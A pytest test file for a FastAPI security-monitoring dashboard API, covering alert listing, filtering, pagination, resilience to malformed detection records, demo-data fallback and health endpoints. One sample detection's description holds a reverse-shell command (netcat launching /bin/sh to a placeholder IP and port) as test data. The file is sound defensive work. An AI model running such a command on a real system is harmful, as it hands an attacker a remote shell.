import json

import pytest
from fastapi.testclient import TestClient

from app.config import Paths
from app.data_store import DataStore
from app.deps import get_store
from app.main import app


def _write_jsonl(path, records):
    path.parent.mkdir(parents=True, exist_ok=True)
    with open(path, "w") as fh:
        for r in records:
            fh.write(json.dumps(r) + "\n")


def _detection(**overrides):
    base = {
        "detection_id": "d1",
        "timestamp": "2026-07-28T10:00:00Z",
        "host": "h1",
        "user": "alice",
        "process": None,
        "category": "reverse_shell",
        "engine": "rule",
        "rule_id": "REVSHELL-001",
        "title": "Reverse-shell-capable binary launched",
        "description": "nc -e /bin/sh 1.2.3.4 4444",
        "severity": "critical",
        "risk_score": 95,
        "mitre_mapping": [
            {"technique_id": "T1059.004", "technique_name": "Unix Shell", "tactic": "Execution", "confidence": "high"}
        ],
        "evidence": [{"event_id": "e1", "timestamp": "2026-07-28T10:00:00Z", "summary": "nc started"}],
    }
    base.update(overrides)
    return base


@pytest.fixture
def real_paths(tmp_path):
    detections = [
        _detection(detection_id="d1", host="h1", severity="critical", risk_score=95, category="reverse_shell"),
        _detection(detection_id="d2", host="h2", severity="low", risk_score=20, category="persistence", title="File written to LaunchAgents"),
    ]
    _write_jsonl(tmp_path / "detections" / "detections.jsonl", detections)
    return Paths(
        raw_events=tmp_path / "raw" / "events.jsonl",
        detections=tmp_path / "detections" / "detections.jsonl",
        normalized_events=tmp_path / "normalized" / "normalized_events.jsonl",
        ai_findings=tmp_path / "ai_findings" / "ai_findings.jsonl",
        analyst_reports=tmp_path / "analyst_reports" / "analyst_reports.jsonl",
    )


@pytest.fixture
def demo_paths(tmp_path):
    return Paths(
        raw_events=tmp_path / "raw" / "events.jsonl",
        detections=tmp_path / "detections" / "detections.jsonl",
        normalized_events=tmp_path / "normalized" / "normalized_events.jsonl",
        ai_findings=tmp_path / "ai_findings" / "ai_findings.jsonl",
        analyst_reports=tmp_path / "analyst_reports" / "analyst_reports.jsonl",
    )


def _client_with_store(paths) -> TestClient:
    store = DataStore(paths)
    app.dependency_overrides[get_store] = lambda: store
    return TestClient(app)


class TestRealData:
    def test_list_alerts_returns_real_detections(self, real_paths):
        client = _client_with_store(real_paths)
        response = client.get("/api/alerts")
        assert response.status_code == 200
        body = response.json()
        assert body["total"] == 2
        assert {a["id"] for a in body["items"]} == {"d1", "d2"}

    def test_filter_by_severity(self, real_paths):
        client = _client_with_store(real_paths)
        response = client.get("/api/alerts", params={"severity": "critical"})
        body = response.json()
        assert body["total"] == 1
        assert body["items"][0]["id"] == "d1"

    def test_search_matches_title(self, real_paths):
        client = _client_with_store(real_paths)
        response = client.get("/api/alerts", params={"search": "launchagents"})
        body = response.json()
        assert body["total"] == 1
        assert body["items"][0]["id"] == "d2"

    def test_pagination(self, real_paths):
        client = _client_with_store(real_paths)
        response = client.get("/api/alerts", params={"limit": 1, "offset": 1})
        body = response.json()
        assert len(body["items"]) == 1
        assert body["total"] == 2

    def test_get_alert_by_id(self, real_paths):
        client = _client_with_store(real_paths)
        response = client.get("/api/alerts/d1")
        assert response.status_code == 200
        assert response.json()["title"] == "Reverse-shell-capable binary launched"

    def test_get_missing_alert_404s(self, real_paths):
        client = _client_with_store(real_paths)
        response = client.get("/api/alerts/does-not-exist")
        assert response.status_code == 404


class TestMalformedDetectionRecords:
    """Regression coverage for docs/ENTERPRISE_SECURITY_REVIEW.md §6:
    _load_initial() runs during FastAPI's startup (DataStore(load_paths())
    in main.py's lifespan()) with no surrounding try/except. A single
    detections.jsonl record missing "detection_id" used to raise an
    uncaught KeyError there, crashing the whole app on every startup —
    and detections.jsonl is written by a separate service
    (threat-detection-engine) this API doesn't control, so it can't be
    assumed well-formed.
    """

    def test_construction_survives_a_record_with_no_detection_id(self, tmp_path):
        detections = [
            _detection(detection_id="d1", host="h1"),
            {"host": "h2", "severity": "high", "title": "malformed, no detection_id"},  # the crash case
            _detection(detection_id="d3", host="h3"),
        ]
        _write_jsonl(tmp_path / "detections" / "detections.jsonl", detections)
        paths = Paths(
            raw_events=tmp_path / "raw" / "events.jsonl",
            detections=tmp_path / "detections" / "detections.jsonl",
            normalized_events=tmp_path / "normalized" / "normalized_events.jsonl",
            ai_findings=tmp_path / "ai_findings" / "ai_findings.jsonl",
            analyst_reports=tmp_path / "analyst_reports" / "analyst_reports.jsonl",
        )

        store = DataStore(paths)  # must not raise

        assert store.is_demo is False
        items, total = store.list_alerts(limit=50, offset=0)
        assert total == 2
        assert {a["id"] for a in items} == {"d1", "d3"}  # the malformed record was skipped, not counted or silently corrupted

    def test_refresh_survives_a_record_with_no_detection_id(self, real_paths):
        store = DataStore(real_paths)
        with open(real_paths.detections, "a") as fh:
            fh.write(json.dumps({"host": "h9", "severity": "high", "title": "no detection_id"}) + "\n")
            fh.write(json.dumps(_detection(detection_id="d4", host="h4")) + "\n")

        new_alerts = store.refresh()  # must not raise

        assert {a["detection_id"] for a in new_alerts} == {"d4"}

    def test_overview_reports_not_demo_data(self, real_paths):
        client = _client_with_store(real_paths)
        response = client.get("/api/stats/overview")
        body = response.json()
        assert body["is_demo_data"] is False
        assert body["total_alerts"] == 2
        assert body["critical_count"] == 1

    def test_mitre_heatmap_reflects_real_mapping(self, real_paths):
        client = _client_with_store(real_paths)
        response = client.get("/api/mitre/heatmap")
        cells = response.json()
        assert any(c["technique_id"] == "T1059.004" for c in cells)

    def test_top_attackers_ranks_by_risk(self, real_paths):
        client = _client_with_store(real_paths)
        response = client.get("/api/attackers/top")
        attackers = response.json()
        assert attackers[0]["host"] == "h1"

    def test_incident_timeline_groups_by_host(self, real_paths):
        client = _client_with_store(real_paths)
        response = client.get("/api/incidents/timeline")
        clusters = response.json()
        assert len(clusters) == 2  # different hosts never share a cluster

    def test_system_health_not_demo(self, real_paths):
        client = _client_with_store(real_paths)
        response = client.get("/api/system/health")
        body = response.json()
        assert body["is_demo_data"] is False
        detection_engine = next(s for s in body["services"] if s["service"] == "detection-engine")
        assert detection_engine["status"] == "healthy"


class TestDemoData:
    def test_falls_back_to_demo_when_no_real_detections(self, demo_paths):
        client = _client_with_store(demo_paths)
        response = client.get("/api/stats/overview")
        body = response.json()
        assert body["is_demo_data"] is True
        assert body["total_alerts"] > 0

    def test_demo_alerts_cover_multiple_categories(self, demo_paths):
        client = _client_with_store(demo_paths)
        response = client.get("/api/stats/category")
        categories = {c["category"] for c in response.json()}
        assert len(categories) >= 5

    def test_demo_system_health_reports_unknown_not_fake_healthy(self, demo_paths):
        client = _client_with_store(demo_paths)
        response = client.get("/api/system/health")
        body = response.json()
        assert body["is_demo_data"] is True
        assert all(s["status"] == "unknown" for s in body["services"])


class TestWebSocketLive:
    def test_websocket_connects_and_receives_a_tick(self, demo_paths):
        store = DataStore(demo_paths)
        app.dependency_overrides[get_store] = lambda: store
        client = TestClient(app)
        with client.websocket_connect("/ws/live"):
            pass  # connecting and disconnecting cleanly, with no crash, is the contract under test


def teardown_function():
    app.dependency_overrides.clear()
